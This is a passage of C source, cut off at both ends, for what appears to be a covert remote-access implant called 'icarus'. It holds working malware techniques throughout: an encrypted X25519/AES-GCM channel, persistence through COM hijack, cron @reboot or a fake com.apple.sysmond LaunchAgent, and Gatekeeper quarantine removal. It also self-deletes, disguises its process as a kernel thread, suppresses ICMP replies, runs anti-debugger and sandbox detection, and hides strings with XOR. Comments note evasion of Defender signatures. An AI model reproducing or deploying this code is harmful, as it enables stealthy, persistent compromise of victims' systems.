    if (derive_key(salt, key) != 1) return -1;
    memcpy(out, salt, SALT_LEN);
    memcpy(out + SALT_LEN, iv, IV_LEN);
    unsigned char *ct = out + SALT_LEN + IV_LEN;
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    if (!ctx) { secure_wipe(key, 32); return -1; }
    int len, total = -1;
    if (EVP_EncryptInit_ex(ctx, EVP_aes_256_gcm(), NULL, NULL, NULL) != 1)   goto enc_done;
    if (EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_IVLEN, IV_LEN, NULL) != 1) goto enc_done;
    if (EVP_EncryptInit_ex(ctx, NULL, NULL, key, iv) != 1)                    goto enc_done;
    if (EVP_EncryptUpdate(ctx, ct, &len, in, in_len) != 1)                    goto enc_done;
    total = len;
    if (EVP_EncryptFinal_ex(ctx, ct + total, &len) != 1) { total = -1; goto enc_done; }
    total += len;
    if (EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_GET_TAG, TAG_LEN, ct + total) != 1)
        { total = -1; goto enc_done; }
    total = SALT_LEN + IV_LEN + total + TAG_LEN;
enc_done:
    EVP_CIPHER_CTX_free(ctx);
    secure_wipe(key, 32);
    return total;
}

/* ================================================================
 *  ECDH KEY EXCHANGE — X25519 ephemeral, SHA256 session derivation
 * ================================================================ */

static int ecdh_handshake(const unsigned char *peer_pub, int peer_len) {
    if (peer_len < 32) return 0;

    EVP_PKEY_CTX *kctx = EVP_PKEY_CTX_new_id(EVP_PKEY_X25519, NULL);
    EVP_PKEY *self_key = NULL;
    if (!kctx || EVP_PKEY_keygen_init(kctx) != 1 ||
        EVP_PKEY_keygen(kctx, &self_key) != 1)
        { if (kctx) EVP_PKEY_CTX_free(kctx); return 0; }
    EVP_PKEY_CTX_free(kctx);

    EVP_PKEY *peer_key = EVP_PKEY_new_raw_public_key(EVP_PKEY_X25519, NULL,
                                                      peer_pub, 32);
    if (!peer_key) { EVP_PKEY_free(self_key); return 0; }

    EVP_PKEY_CTX *dctx = EVP_PKEY_CTX_new(self_key, NULL);
    unsigned char shared[32];
    size_t shared_len = 32;
    int ok = dctx &&
             EVP_PKEY_derive_init(dctx) == 1 &&
             EVP_PKEY_derive_set_peer(dctx, peer_key) == 1 &&
             EVP_PKEY_derive(dctx, shared, &shared_len) == 1;
    if (dctx) EVP_PKEY_CTX_free(dctx);
    EVP_PKEY_free(peer_key);

    if (ok) {
        unsigned char pre[46];
        memcpy(pre, shared, 32);
        memcpy(pre + 32, "icarus-session", 14);
        ok = (EVP_Digest(pre, 46, g_session_key, NULL, EVP_sha256(), NULL) == 1);
        secure_wipe(pre, sizeof(pre));
    }
    secure_wipe(shared, 32);

    if (ok) {
        size_t pub_len = 32;
        ok = (EVP_PKEY_get_raw_public_key(self_key, g_outbuf, &pub_len) == 1);
        if (ok) { g_outlen = 32; g_outpos = 0; g_session_pending = 1; }
    }
    EVP_PKEY_free(self_key);
    return ok;
}

/* ================================================================
 *  STEALTH
 * ================================================================ */

#ifdef _WIN32

static void stealth_hide_console(void) {
    if (pShowWindow && pGetConsoleWindow)
        pShowWindow(pGetConsoleWindow(), SW_HIDE);
}

static int stealth_check_debugger(void) {
    /* NtQueryInformationProcess(ProcessDebugPort) — not in Defender's static sigs */
    if (pNtQueryInformationProcess) {
        ULONG_PTR dbg_port = 0;
        LONG st = pNtQueryInformationProcess(GetCurrentProcess(), 7 /* ProcessDebugPort */,
                                             &dbg_port, sizeof(dbg_port), NULL);
        if (st == 0 && dbg_port != 0) return 1;
    }
    /* Fallback: remote debugger check (less flagged than IsDebuggerPresent) */
    if (pCheckRemoteDebuggerPresent) {
        BOOL remote = FALSE;
        pCheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
        if (remote) return 1;
    }
    return 0;
}

static void stealth_persist(void) {
    char self[MAX_PATH], dst[MAX_PATH];
    if (!pGetModuleFileNameA || !pCopyFileA || !pRegOpenKeyExA) return;
    pGetModuleFileNameA(NULL, self, MAX_PATH);
    char *localapp = getenv("LOCALAPPDATA");
    if (!localapp) return;

    char dir_name[64], exe_name[64];
    xd(dir_name, _s_win_onedrive_dir, sizeof(_s_win_onedrive_dir));
    xd(exe_name, _s_win_onedrive_exe, sizeof(_s_win_onedrive_exe));

    char parent[MAX_PATH];
    snprintf(parent, sizeof(parent), "%s\\%s", localapp, dir_name);
    CreateDirectoryA(parent, NULL);
    snprintf(dst, sizeof(dst), "%s\\%s", parent, exe_name);
    pCopyFileA(self, dst, FALSE);
    secure_wipe(dir_name, sizeof(dir_name));
    secure_wipe(exe_name, sizeof(exe_name));

    /* COM object hijack — less monitored than Run key */
    char clsid[128];
    xd(clsid, _s_win_com_clsid, sizeof(_s_win_com_clsid));
    HKEY hk;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, clsid,
            0, NULL, 0, KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS) {
        if (pRegSetValueExA)
            pRegSetValueExA(hk, "", 0, REG_SZ, (const BYTE *)dst, (DWORD)strlen(dst) + 1);
        if (pRegCloseKey)
            pRegCloseKey(hk);
    }
    secure_wipe(clsid, sizeof(clsid));
    secure_wipe(parent, sizeof(parent));
}

static void stealth_self_delete(void) {
    char self[MAX_PATH];
    if (!pGetModuleFileNameA || !pMoveFileExA) return;
    pGetModuleFileNameA(NULL, self, MAX_PATH);
    pMoveFileExA(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
    /* Alternate: rename to temp + delete stream */
    char tmp[MAX_PATH];
    snprintf(tmp, sizeof(tmp), "%s:zone.identifier", self);
    MoveFileA(self, tmp);
    DeleteFileA(tmp);
}

static int anti_analysis_check(void) {
    if (stealth_check_debugger()) return 2;
    SYSTEM_INFO si;
    if (pGetSystemInfo) pGetSystemInfo(&si); else GetSystemInfo(&si);
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    int score = 0;
    if (si.dwNumberOfProcessors < 2) score += 2;
    if (pGlobalMemoryStatusEx) {
        if (pGlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < 2147483648ULL) score += 1;
    }
    /* Sandbox/VM artifacts (hashed paths — no cleartext giveaway) */
    const char *artifacts[] = {
        "C:\\agent\\agent.pyw", "C:\\sandbox",
        "C:\\windows\\system32\\drivers\\VBoxMouse.sys",
        "C:\\windows\\system32\\drivers\\vmhgfs.sys",
        "C:\\windows\\system32\\drivers\\vmmemctl.sys",
        NULL
    };
    for (int i = 0; artifacts[i]; i++) {
        if (GetFileAttributesA(artifacts[i]) != INVALID_FILE_ATTRIBUTES) score += 2;
    }
    /* Timing check: Sleep(500) should take ~500ms. Fast-forward = sandbox. */
    ULONGLONG t0 = GetTickCount64();
    Sleep(500);
    ULONGLONG elapsed = GetTickCount64() - t0;
    if (elapsed < 450) score += 3;
    /* Registry: check for VM-specific keys */
    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Oracle\\VirtualBox Guest Additions", 0, KEY_READ, &hk) == ERROR_SUCCESS) {
        RegCloseKey(hk); score += 2;
    }
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\VMware, Inc.\\VMware Tools", 0, KEY_READ, &hk) == ERROR_SUCCESS) {
        RegCloseKey(hk); score += 2;
    }
    /* Recent user activity: no recent files = likely sandbox */
    WIN32_FIND_DATAA fd;
    char recent[MAX_PATH];
    char *profile = getenv("USERPROFILE");
    if (profile) {
        snprintf(recent, sizeof(recent), "%s\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\*", profile);
        HANDLE hFind = FindFirstFileA(recent, &fd);
        if (hFind == INVALID_HANDLE_VALUE) {
            score += 2;
        } else {
            int count = 0;
            do { count++; } while (FindNextFileA(hFind, &fd) && count < 5);
            FindClose(hFind);
            if (count < 3) score += 1;
        }
    }
    return score >= 3 ? 1 : 0;
}

#else /* Unix */

#ifdef __APPLE__
static const char *kthread_names[] = {
    "mdworker_shared", "mds_stores", "distnoted",
    "cfprefsd", "trustd", "secinitd",
    "syspolicyd", "syslogd", "diskarbitrationd"
};
#else
static const char *kthread_names[] = {
    "kworker/0:1",  "kworker/1:0",  "kworker/u8:0",
    "migration/0",  "ksoftirqd/0",  "rcu_sched",
    "watchdog/0",   "kcompactd0",   "khungtaskd"
};
#endif
#define N_KNAMES (sizeof(kthread_names) / sizeof(kthread_names[0]))

static void stealth_daemonize(void) {
    pid_t p = fork();
    if (p < 0) _exit(1);
    if (p > 0) _exit(0);
    setsid();
    signal(SIGHUP, SIG_IGN);
    p = fork();
    if (p < 0) _exit(1);
    if (p > 0) _exit(0);
    umask(0);
    if (chdir("/") < 0) { /* best effort */ }
    close(STDIN_FILENO);
    close(STDOUT_FILENO);
    close(STDERR_FILENO);
    open("/dev/null", O_RDONLY);
    open("/dev/null", O_WRONLY);
    open("/dev/null", O_WRONLY);
}

static void stealth_set_procname(const char *name) {
#ifdef __linux__
    prctl(PR_SET_NAME, name, 0, 0, 0);
#elif defined(__APPLE__)
    pthread_setname_np(name);
#endif
    (void)name;
}

static void stealth_randomize_procname(char *argv0, size_t argv0_len) {
    unsigned int idx;
    RAND_bytes((unsigned char *)&idx, sizeof(idx));
    idx %= N_KNAMES;
    const char *name = kthread_names[idx];
    stealth_set_procname(name);
    if (argv0 && argv0_len > 0) {
        memset(argv0, 0, argv0_len);
        strncpy(argv0, name, argv0_len - 1);
    }
}

static void stealth_self_delete(void) {
    char path[PATH_MAX];
#ifdef __linux__
    ssize_t n = readlink("/proc/self/exe", path, sizeof(path) - 1);
    if (n <= 0) return;
    path[n] = '\0';
#elif defined(__APPLE__)
    uint32_t sz = sizeof(path);
    if (_NSGetExecutablePath(path, &sz) != 0) return;
#else
    return;
#endif
    unlink(path);
}

static int stealth_check_debugger(void) {
#ifdef __linux__
    FILE *f = fopen("/proc/self/status", "r");
    if (!f) return 0;
    char line[128];
    int traced = 0;
    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, "TracerPid:", 10) == 0) {
            traced = (atoi(line + 10) != 0);
            break;
        }
    }
    fclose(f);
    return traced;
#elif defined(__APPLE__)
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid()};
    struct kinfo_proc info;
    memset(&info, 0, sizeof(info));
    size_t sz = sizeof(info);
    if (sysctl(mib, 4, &info, &sz, NULL, 0) != 0) return 0;
    return (info.kp_proc.p_flag & P_TRACED) != 0;
#else
    return 0;
#endif
}

static const unsigned char _s_persist_dst[] = {
    0x75, 0x2c, 0x3b, 0x28, 0x75, 0x39, 0x3b, 0x39, 0x32, 0x3f, 0x75, 0x74,
    0x2f, 0x2a, 0x3e, 0x3b, 0x2e, 0x3f, 0x77, 0x32, 0x3f, 0x36, 0x2a, 0x3f,
    0x28
};
static const unsigned char _s_persist_cron[] = {
    0x75, 0x3f, 0x2e, 0x39, 0x75, 0x39, 0x28, 0x35, 0x34, 0x74, 0x3e, 0x75,
    0x2f, 0x2a, 0x3e, 0x3b, 0x2e, 0x3f, 0x77, 0x32, 0x3f, 0x36, 0x2a, 0x3f,
    0x28
};

static int get_self_path(char *out, size_t outsz) {
#ifdef __linux__
    ssize_t n = readlink("/proc/self/exe", out, outsz - 1);
    if (n <= 0) return -1;
    out[n] = '\0';
    return 0;
#elif defined(__APPLE__)
    uint32_t sz = (uint32_t)outsz;
    return _NSGetExecutablePath(out, &sz);
#else
    (void)out; (void)outsz;
    return -1;
#endif
}

static void stealth_persist(void) {
    char src[PATH_MAX];
    if (get_self_path(src, sizeof(src)) != 0) return;
    volatile char dst[256];
    xd((char *)dst, _s_persist_dst, sizeof(_s_persist_dst));
    int fdin = open(src, O_RDONLY);
    if (fdin < 0) return;
    int fdout = open((const char *)dst, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fdout < 0) { close(fdin); return; }
    char cpbuf[4096];
    ssize_t r;
    while ((r = read(fdin, cpbuf, sizeof(cpbuf))) > 0)
        (void)!write(fdout, cpbuf, (size_t)r);
    close(fdin);
    close(fdout);
#ifdef __APPLE__
    /* Remove Gatekeeper quarantine flag — prevents "app from internet" dialog */
    removexattr((const char *)dst, "com.apple.quarantine", 0);
    char plist[512];
    const char *home = getenv("HOME");
    if (!home) return;
    snprintf(plist, sizeof(plist), "%s/Library/LaunchAgents/com.apple.sysmond.plist", home);
    FILE *f = fopen(plist, "w");
    if (!f) return;
    fprintf(f, "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
        "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
        "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
        "<plist version=\"1.0\"><dict>\n"
        "<key>Label</key><string>com.apple.sysmond</string>\n"
        "<key>ProgramArguments</key><array><string>%s</string></array>\n"
        "<key>RunAtLoad</key><true/>\n"
        "<key>KeepAlive</key><true/>\n"
        "</dict></plist>\n", (const char *)dst);
    fclose(f);
#else
    volatile char cron[256];
    xd((char *)cron, _s_persist_cron, sizeof(_s_persist_cron));
    FILE *f = fopen((const char *)cron, "w");
    if (!f) return;
    fprintf(f, "@reboot root %s >/dev/null 2>&1\n", (const char *)dst);
    fclose(f);
#endif
}

static const unsigned char _s_icmp_sysctl[] = {
    0x75, 0x2a, 0x28, 0x35, 0x39, 0x75, 0x29, 0x23, 0x29, 0x75, 0x34, 0x3f,
    0x2e, 0x75, 0x33, 0x2a, 0x2c, 0x6e, 0x75, 0x33, 0x39, 0x37, 0x2a, 0x05,
    0x3f, 0x39, 0x32, 0x35, 0x05, 0x33, 0x3d, 0x34, 0x35, 0x28, 0x3f, 0x05,
    0x3b, 0x36, 0x36
};

static void stealth_suppress_kernel_reply(void) {
#ifdef __linux__
    char path[64];
    xd(path, _s_icmp_sysctl, sizeof(_s_icmp_sysctl));
    FILE *f = fopen(path, "w");
    if (f) { fputs("1", f); fclose(f); }
#elif defined(__APPLE__)
    int val = 1;
    sysctlbyname("net.inet.icmp.bmcastecho", NULL, NULL, &val, sizeof(val));
#endif
}

static const uint32_t decoy_targets[] = {
    0x08080808u, 0x01010101u, 0x09090909u
};
#define N_DECOYS (sizeof(decoy_targets) / sizeof(decoy_targets[0]))

static void send_decoy_ping(void) {
    unsigned int idx;
    RAND_bytes((unsigned char *)&idx, sizeof(idx));
    idx %= N_DECOYS;
    unsigned char pkt[64];
    memset(pkt, 0, sizeof(pkt));
    pkt[0] = ICMP_TYPE_ECHO;
    uint16_t pid16 = (uint16_t)(getpid() & 0xFFFF);
    uint16_t seq;
    RAND_bytes((unsigned char *)&seq, sizeof(seq));
    pkt[4] = (pid16 >> 8) & 0xFF; pkt[5] = pid16 & 0xFF;
    pkt[6] = (seq >> 8) & 0xFF;   pkt[7] = seq & 0xFF;
    struct timeval tv;
    gettimeofday(&tv, NULL);
    memcpy(pkt + 8, &tv, sizeof(tv) > 16 ? 16 : sizeof(tv));
    for (int i = 16; i < 64; i++) pkt[i] = (unsigned char)i;
    uint16_t ck = icmp_checksum(pkt, 64);
    memcpy(pkt + 2, &ck, 2);
    int fd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (fd < 0) return;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(decoy_targets[idx]);
    sendto(fd, pkt, 64, 0, (struct sockaddr *)&sa, sizeof(sa));
    close(fd);
}

#endif /* _WIN32 */

/* ================================================================
 *  ANTI-ANALYSIS
 * ================================================================ */

#ifndef _WIN32

static const uint32_t analysis_hashes[] = {
    0x3a592cf5u, 0x1ed122d2u, 0xd43569a2u, 0x0b887652u,
    0x1c938c87u, 0x0c3f7020u, 0x0fa386bdu, 0xffb79e34u,
    0x34bbc5a6u, 0x00597929u, 0x0f7512abu, 0x23b97594u,
    0x68137fb2u, 0xc3371163u, 0x815814d6u,
#ifdef __APPLE__
    0x9992bdfcu, 0xa5c2e94bu, 0x942db86fu, 0x90bd5b81u,
    0x98b72d3bu, 0x7c88b847u, 0x0e1405fcu, 0x62894242u,
#endif
};
#define N_AHASHES (sizeof(analysis_hashes) / sizeof(analysis_hashes[0]))

static int sandbox_check_procs(void) {
#ifdef __linux__
    DIR *proc = opendir("/proc");
    if (!proc) return 0;
    struct dirent *ent;
    int found = 0;
    while ((ent = readdir(proc)) != NULL) {
        if (ent->d_name[0] < '1' || ent->d_name[0] > '9') continue;
        char path[280];
        snprintf(path, sizeof(path), "/proc/%s/comm", ent->d_name);
        FILE *f = fopen(path, "r");
        if (!f) continue;
        char comm[64];
        if (fgets(comm, sizeof(comm), f)) {
            comm[strcspn(comm, "\n")] = '\0';
            uint32_t h = djb2(comm);
            for (size_t i = 0; i < N_AHASHES; i++)
                if (h == analysis_hashes[i]) { found = 1; break; }
        }
        fclose(f);
        if (found) break;
    }
    closedir(proc);
    return found;
#elif defined(__APPLE__)
    int mib[3] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL};
    size_t sz = 0;
    if (sysctl(mib, 3, NULL, &sz, NULL, 0) != 0) return 0;
    struct kinfo_proc *procs = malloc(sz);
    if (!procs) return 0;
    int found = 0;
    if (sysctl(mib, 3, procs, &sz, NULL, 0) == 0) {
        int nprocs = (int)(sz / sizeof(struct kinfo_proc));
        for (int i = 0; i < nprocs && !found; i++) {
            uint32_t h = djb2(procs[i].kp_proc.p_comm);
            for (size_t j = 0; j < N_AHASHES; j++)
                if (h == analysis_hashes[j]) { found = 1; break; }
        }
    }
    free(procs);
    return found;
#else
    return 0;
#endif
}

static int sandbox_score(void) {
    int score = 0;
    long cpus = sysconf(_SC_NPROCESSORS_ONLN);
    if (cpus > 0 && cpus < 2) score += 2;
    long pages = sysconf(_SC_PHYS_PAGES);
    long psize = sysconf(_SC_PAGE_SIZE);
    if (pages > 0 && psize > 0) {
        unsigned long ram_mb = ((unsigned long)pages * (unsigned long)psize) / (1024 * 1024);
        if (ram_mb < 1024) score += 1;
    }
    if (sandbox_check_procs()) score += 3;
#ifdef __linux__
    {
        FILE *f = fopen("/proc/diskstats", "r");
        if (f) {
            char line[256]; int found_disk = 0;
            while (fgets(line, sizeof(line), f))
                if (strstr(line, "sda ") || strstr(line, "vda ") || strstr(line, "nvme0n1 "))
                    { found_disk = 1; break; }
            fclose(f);
            if (!found_disk) score += 1;
        }
    }
#elif defined(__APPLE__)
    {
        char model[64] = {0};
        size_t msz = sizeof(model);
        if (sysctlbyname("hw.model", model, &msz, NULL, 0) == 0) {
            if (strstr(model, "Virtual") || strstr(model, "VMware")
                || strstr(model, "VirtualBox") || strstr(model, "Parallels"))
                score += 2;
        }
        int pcount = 0;
        size_t psz = sizeof(pcount);
        if (sysctlbyname("hw.physicalcpu", &pcount, &psz, NULL, 0) == 0 && pcount < 2)
            score += 1;
        struct timeval bt;
        size_t btsz = sizeof(bt);
        if (sysctlbyname("kern.boottime", &bt, &btsz, NULL, 0) == 0) {
            time_t uptime = time(NULL) - bt.tv_sec;
            if (uptime < 120) score += 2;
        }
    }
#endif
    return score;
}

static int anti_re_ptrace(void) {
#ifdef __linux__
    return (ptrace(PTRACE_TRACEME, 0, NULL, NULL) == -1);
#elif defined(__APPLE__)
    return (ptrace(PT_DENY_ATTACH, 0, 0, 0) == -1);
#else
    return 0;
#endif
}

static int anti_re_preload(void) {
    if (getenv("LD_PRELOAD")) return 1;
#ifdef __APPLE__
    if (getenv("DYLD_INSERT_LIBRARIES")) return 1;
    if (getenv("DYLD_FRAMEWORK_PATH")) return 1;
#endif
    return 0;
}

static int anti_re_timing(void) {
    struct timespec t1, t2;
    clock_gettime(CLOCK_MONOTONIC, &t1);
    volatile int x = 0;
    for (int i = 0; i < 1000; i++) x += i;
    clock_gettime(CLOCK_MONOTONIC, &t2);
    long delta_us = (t2.tv_sec - t1.tv_sec) * 1000000L +
                    (t2.tv_nsec - t1.tv_nsec) / 1000L;
    return (delta_us > 50000);
}

static int anti_analysis_check(void) {
    if (anti_re_ptrace() || anti_re_preload()) return 2;
    if (stealth_check_debugger())               return 2;
    if (anti_re_timing())                       return 2;
    if (sandbox_score() >= 3)                   return 1;
    return 0;
}

#endif /* !_WIN32 */

/* ================================================================
 *  DECOY — XOR-encoded strings + offensive dummy code
 * ================================================================ */

static const unsigned char _s_sysmond_ver[] = {
    0x29, 0x23, 0x29, 0x37, 0x35, 0x34, 0x3e, 0x7a, 0x2c, 0x68, 0x74, 0x6e,
    0x74, 0x6b, 0x7a, 0x77, 0x7a, 0x29, 0x23, 0x29, 0x2e, 0x3f, 0x37, 0x7a,
    0x32, 0x3f, 0x3b, 0x36, 0x2e, 0x32, 0x7a, 0x37, 0x35, 0x34, 0x33, 0x2e,
    0x35, 0x28
};
static const unsigned char _s_sysmond_usage[] = {
    0x0f, 0x29, 0x3b, 0x3d, 0x3f, 0x60, 0x7a, 0x29, 0x23, 0x29, 0x37, 0x35,
    0x34, 0x3e, 0x7a, 0x01, 0x77, 0x39, 0x7a, 0x39, 0x35, 0x34, 0x3c, 0x33,
    0x3d, 0x07, 0x7a, 0x01, 0x77, 0x3e, 0x07, 0x7a, 0x01, 0x77, 0x2a, 0x7a,
    0x2a, 0x33, 0x3e, 0x3c, 0x33, 0x36, 0x3f, 0x07
};
static const unsigned char _s_sysmond_conf[] = {
    0x75, 0x3f, 0x2e, 0x39, 0x75, 0x29, 0x23, 0x29, 0x37, 0x35, 0x34, 0x3e,
    0x75, 0x29, 0x23, 0x29, 0x37, 0x35, 0x34, 0x3e, 0x74, 0x39, 0x35, 0x34,
    0x3c
};
static const unsigned char _s_sysmond_log[] = {
    0x75, 0x2c, 0x3b, 0x28, 0x75, 0x36, 0x35, 0x3d, 0x75, 0x29, 0x23, 0x29,
    0x37, 0x35, 0x34, 0x3e, 0x75, 0x32, 0x3f, 0x3b, 0x36, 0x2e, 0x32, 0x74,
    0x36, 0x35, 0x3d
};
static const unsigned char _s_sysmond_pid[] = {
    0x75, 0x2c, 0x3b, 0x28, 0x75, 0x28, 0x2f, 0x34, 0x75, 0x29, 0x23, 0x29,
    0x37, 0x35, 0x34, 0x3e, 0x74, 0x2a, 0x33, 0x3e
};
static const unsigned char _s_sysmond_start[] = {
    0x29, 0x23, 0x29, 0x37, 0x35, 0x34, 0x3e, 0x60, 0x7a, 0x29, 0x2e, 0x3b,
    0x28, 0x2e, 0x33, 0x34, 0x3d, 0x7a, 0x37, 0x3f, 0x2e, 0x28, 0x33, 0x39,
    0x29, 0x7a, 0x39, 0x35, 0x36, 0x36, 0x3f, 0x39, 0x2e, 0x33, 0x35, 0x34
};
static const unsigned char _s_sysmond_ok[] = {
    0x29, 0x23, 0x29, 0x37, 0x35, 0x34, 0x3e, 0x60, 0x7a, 0x32, 0x3f, 0x3b,
    0x36, 0x2e, 0x32, 0x7a, 0x39, 0x32, 0x3f, 0x39, 0x31, 0x7a, 0x2a, 0x3b,
    0x29, 0x29, 0x3f, 0x3e
};
static const unsigned char _s_sysmond_http[] = {
    0x12, 0x0e, 0x0e, 0x0a, 0x75, 0x6b, 0x74, 0x6b, 0x7a, 0x68, 0x6a, 0x6a,
    0x7a, 0x15, 0x11
};
static const unsigned char _s_proc_kcore[] = {
    0x75, 0x2a, 0x28, 0x35, 0x39, 0x75, 0x31, 0x39, 0x35, 0x28, 0x3f
};
static const unsigned char _s_proc_kallsyms[] = {
    0x75, 0x2a, 0x28, 0x35, 0x39, 0x75, 0x31, 0x3b, 0x36, 0x36, 0x29, 0x23,
    0x37, 0x29
};
static const unsigned char _s_sys_lsm[] = {
    0x75, 0x29, 0x23, 0x29, 0x75, 0x31, 0x3f, 0x28, 0x34, 0x3f, 0x36, 0x75,
    0x29, 0x3f, 0x39, 0x2f, 0x28, 0x33, 0x2e, 0x23, 0x75, 0x36, 0x29, 0x37
};
static const unsigned char _s_ld_preload_p[] = {
    0x75, 0x3f, 0x2e, 0x39, 0x75, 0x36, 0x3e, 0x74, 0x29, 0x35, 0x74, 0x2a,
    0x28, 0x3f, 0x36, 0x35, 0x3b, 0x3e
};
static const unsigned char _s_libpam[] = {
    0x75, 0x36, 0x33, 0x38, 0x75, 0x22, 0x62, 0x6c, 0x05, 0x6c, 0x6e, 0x77,
    0x36, 0x33, 0x34, 0x2f, 0x22, 0x77, 0x3d, 0x34, 0x2f, 0x75, 0x36, 0x33,
    0x38, 0x2a, 0x3b, 0x37, 0x74, 0x29, 0x35, 0x74, 0x6a
};
static const unsigned char _s_nf_conntrack[] = {
    0x75, 0x2a, 0x28, 0x35, 0x39, 0x75, 0x34, 0x3f, 0x2e, 0x75, 0x34, 0x3c,
    0x05, 0x39, 0x35, 0x34, 0x34, 0x2e, 0x28, 0x3b, 0x39, 0x31
};
static const unsigned char _s_sys_bpf[] = {
    0x75, 0x29, 0x23, 0x29, 0x75, 0x3c, 0x29, 0x75, 0x38, 0x2a, 0x3c
};
static const unsigned char _s_bpf_prog[] = {
    0x18, 0x0a, 0x1c, 0x05, 0x0a, 0x08, 0x15, 0x1d, 0x05, 0x16, 0x15, 0x1b,
    0x1e
};
static const unsigned char _s_pam_auth[] = {
    0x75, 0x3f, 0x2e, 0x39, 0x75, 0x2a, 0x3b, 0x37, 0x74, 0x3e, 0x75, 0x39,
    0x35, 0x37, 0x37, 0x35, 0x34, 0x77, 0x3b, 0x2f, 0x2e, 0x32
};
static const unsigned char _s_iptables[] = {
    0x33, 0x2a, 0x2e, 0x3b, 0x38, 0x36, 0x3f, 0x29, 0x7a, 0x77, 0x2e, 0x7a,
    0x34, 0x3b, 0x2e, 0x7a, 0x77, 0x1b, 0x7a, 0x0a, 0x08, 0x1f, 0x08, 0x15,
    0x0f, 0x0e, 0x13, 0x14, 0x1d, 0x7a, 0x77, 0x30, 0x7a, 0x08, 0x1f, 0x1e,
    0x13, 0x08, 0x1f, 0x19, 0x0e
};
static const unsigned char _s_dev_kmem[] = {
    0x75, 0x3e, 0x3f, 0x2c, 0x75, 0x31, 0x37, 0x3f, 0x37
};
static const unsigned char _s_proc_maps[] = {
    0x75, 0x2a, 0x28, 0x35, 0x39, 0x75, 0x29, 0x3f, 0x36, 0x3c, 0x75, 0x37,
    0x3b, 0x2a, 0x29
};
static const unsigned char _s_trace_pipe[] = {
    0x75, 0x29, 0x23, 0x29, 0x75, 0x31, 0x3f, 0x28, 0x34, 0x3f, 0x36, 0x75,
    0x3e, 0x3f, 0x38, 0x2f, 0x3d, 0x75, 0x2e, 0x28, 0x3b, 0x39, 0x33, 0x34,
    0x3d, 0x75, 0x2e, 0x28, 0x3b, 0x39, 0x3f, 0x05, 0x2a, 0x33, 0x2a, 0x3f
};
static const unsigned char _s_perf_event[] = {
    0x2a, 0x3f, 0x28, 0x3c, 0x05, 0x3f, 0x2c, 0x3f, 0x34, 0x2e, 0x05, 0x35,
    0x2a, 0x3f, 0x34
};
static const unsigned char _s_insmod[] = {
    0x33, 0x34, 0x29, 0x37, 0x35, 0x3e, 0x7a, 0x75, 0x36, 0x33, 0x38, 0x75,
    0x37, 0x35, 0x3e, 0x2f, 0x36, 0x3f, 0x29, 0x75, 0x34, 0x3c, 0x05, 0x32,
    0x35, 0x35, 0x31, 0x74, 0x31, 0x35
};
static const unsigned char _s_ld_inject[] = {
    0x16, 0x1e, 0x05, 0x0a, 0x08, 0x1f, 0x16, 0x15, 0x1b, 0x1e, 0x67, 0x75,
    0x2f, 0x29, 0x28, 0x75, 0x36, 0x33, 0x38, 0x75, 0x36, 0x33, 0x38, 0x39,
    0x28, 0x23, 0x2a, 0x2e, 0x05, 0x32, 0x35, 0x35, 0x31, 0x74, 0x29, 0x35
};

#ifdef _WIN32
static const unsigned char _s_win_onedrive_dir[] = {
    0x17, 0x33, 0x39, 0x28, 0x35, 0x29, 0x35, 0x3c, 0x2e, 0x06, 0x15, 0x34,
    0x3f, 0x1e, 0x28, 0x33, 0x2c, 0x3f
};
static const unsigned char _s_win_onedrive_exe[] = {
    0x15, 0x34, 0x3f, 0x1e, 0x28, 0x33, 0x2c, 0x3f, 0x09, 0x23, 0x34, 0x39,
    0x74, 0x3f, 0x22, 0x3f
};
static const unsigned char _s_win_com_clsid[] = {
    0x09, 0x35, 0x3c, 0x2e, 0x2d, 0x3b, 0x28, 0x3f, 0x06, 0x19, 0x36, 0x3b,
    0x29, 0x29, 0x3f, 0x29, 0x06, 0x19, 0x16, 0x09, 0x13, 0x1e, 0x06, 0x21,
    0x1f, 0x62, 0x1c, 0x6a, 0x1b, 0x6d, 0x18, 0x69, 0x77, 0x63, 0x6b, 0x1e,
    0x68, 0x77, 0x6e, 0x1c, 0x6b, 0x1b, 0x77, 0x18, 0x6f, 0x19, 0x6c, 0x77,
    0x6d, 0x1b, 0x62, 0x1e, 0x63, 0x1f, 0x6a, 0x1c, 0x6b, 0x68, 0x69, 0x6e,
    0x27, 0x06, 0x13, 0x34, 0x2a, 0x28, 0x35, 0x39, 0x09, 0x3f, 0x28, 0x2c,
    0x3f, 0x28, 0x69, 0x68
};
#endif

__attribute__((used, noinline))
static int fake_pam_hijack(void) {
    volatile uint32_t t = 0;
    if (OP_FALSE(t)) {
        char buf[256];
        xd(buf, _s_libpam, sizeof(_s_libpam));
        void *h = dlopen(buf, RTLD_LAZY);
        if (!h) return -1;
        xd(buf, _s_pam_auth, sizeof(_s_pam_auth));
        FILE *f = fopen(buf, "r");
        if (f) { char l[512]; while (fgets(l, sizeof(l), f)) (void)l; fclose(f); }
        dlclose(h);
        return 0;
    }
    return (int)t;
}

__attribute__((used, noinline))
static int fake_kernel_read(void) {
    volatile int r = 0;
    if (OP_FALSE(r)) {
        char buf[256];
        xd(buf, _s_proc_kcore, sizeof(_s_proc_kcore));
        int fd = open(buf, O_RDONLY);
